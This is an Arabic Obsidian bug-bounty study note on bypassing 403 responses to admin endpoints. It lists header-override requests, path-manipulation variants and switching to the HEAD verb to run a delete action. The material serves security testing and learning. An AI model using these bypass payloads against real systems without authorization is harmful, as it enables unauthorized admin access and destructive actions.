> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[04-authorization-and-access-control/README|🛡️ التحكم بالوصول والصلاحيات]] / [[04-authorization-and-access-control/02-bfla-broken-function-level/README|📁 02-bfla-broken-function-level]]

---

# 🔄 تجاوز صلاحيات الدوال عبر تبديل Verbs والترويسات

> **المرحلة**: 04.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $5,000

---

## ⚡ تكنيكات التجاوز عند استلام 403 Forbidden
إذا أعاد السيرفر `403 Forbidden` عند طلب لوحة الإدارة `/admin`:

### 1. ترويسات إعادة التوجيه والمسار البديل
```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
```

### 2. التلاعب بالمسار (Path Traversal in URL)
- `/admin` (403) -> جرب:
  - `/api/v1/users/..;/admin`
  - `/admin/`
  - `/admin/.`
  - `/admin%20`
  - `/ADMIN` (إذا كان السيرفر غير حساس لحالة الأحرف)

### 3. تبديل Verb إلى HEAD
- إذا كان `GET /admin/delete?user=1` ممنوعاً، أرسل:
```http
HEAD /admin/delete?user=1 HTTP/1.1
```
في بعض السيرفرات ينفذ الأمر بدون إرجاع محتوى!
